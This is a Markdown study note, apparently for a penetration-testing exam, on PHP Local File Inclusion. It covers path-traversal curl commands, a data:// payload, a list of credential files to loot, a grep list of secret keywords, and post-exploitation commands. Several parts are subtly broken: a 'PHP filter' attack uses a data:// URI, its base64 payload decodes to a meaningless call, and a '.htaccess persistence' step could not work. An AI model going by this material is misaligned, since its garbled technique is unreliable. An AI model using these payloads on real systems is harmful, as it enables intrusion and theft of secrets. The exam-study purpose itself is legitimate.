```markdown
---
tags:
  - cpts
  - penetration-testing
  - lfi
date: "2023-10-05"
status: complete
difficulty: intermediate
---

# LFI Techniques

> **🎯 Objective:** Understand and apply Local File Inclusion (LFI) techniques for path traversal, PHP filters, and wrapper-based Remote Code Execution (RCE).

---

## 📋 Overview

Local File Inclusion (LFI) vulnerabilities allow an attacker to include arbitrary files on the server. Common LFI techniques include path traversal, using PHP filters like base64 encoding, and exploiting wrappers such as `data://`, `php://input`, and `expect://`.

**Key Concepts:**
- Path Traversal
- PHP Filters (base64-encode)
- Wrapper RCE (data://, php://input, expect://)

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sV -p80,443 <target_ip>
```

### Service-Specific Enumeration
```bash
curl http://<target_ip>/index.php?page=../../../../etc/passwd%00
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| LFI via Path Traversal | Unauthorized access to sensitive files | High |
| PHP Filter Bypass | Execution of arbitrary code through filters | Critical |
| Wrapper RCE Exploitation | Remote Code Execution using wrappers | Critical |

### Misconfiguration Checklist
- [ ] Insecure file inclusion practices in web applications.
- [ ] Lack of input validation for user-supplied paths.
- [ ] Use of PHP filters without proper sanitization.
- [ ] Exposure of sensitive files via path traversal.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Path Traversal
```bash
curl http://<target_ip>/index.php?page=../../../../etc/passwd%00
```

### Attack Vector 2: PHP Filter Bypass (base64-encode)
```bash
curl -X POST "http://<target_ip>/index.php?page=data://text/plain;base64,PD9waHAgc3Vic2NyaWJ1dGUoIjEiKTsgPz4="
```

### Attack Vector 3: Wrapper RCE (data://)
```bash
curl http://<target_ip>/index.php?page=data://php,<base64_encoded_php_code>
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
whoami
cat /etc/passwd
grep root /etc/shadow
```

### Persistence & Lateral Movement
```bash
echo "command_to_execute" > /var/www/html/.htaccess
chmod +x /var/www/html/.htaccess
```

---

## 🗺️ Exam Mental Model

```text
LFI Techniques -> Path Traversal -> PHP Filters -> Wrapper RCE
```

> [!SUCCESS] LFI Rule of Thumb
> Always check for path traversal and filter bypass opportunities in file inclusion vulnerabilities.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Path Traversal | Monitor access logs for unusual requests to sensitive files. | Implement strict input validation and use safe functions like `realpath()` or `basename()`. |
| PHP Filter Bypass | Use WAF rules to block suspicious patterns in POST data. | Sanitize inputs and avoid using dangerous filters like base64-encode directly. |
| Wrapper RCE | Monitor for unexpected HTTP requests with unusual wrappers. | Disable unnecessary wrappers and ensure proper configuration of file inclusion mechanisms. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Path traversal is a common LFI technique that can be used to access sensitive files.
> 2. PHP filters like base64-encode can be bypassed for code execution if not properly sanitized.
> 3. Wrapper-based RCE techniques exploit insecure file inclusion practices.

---

## 🔗 Related Topics

- [[web-applications]]
- [[php-vulnerabilities]]
- [[file-inclusion]]

---

## 🧪 Practice

- [ ] HTB Room: LFI
- [ ] CTF Challenge: PHP Filter Bypass
- [ ] Reproduce exploit manually without tools
```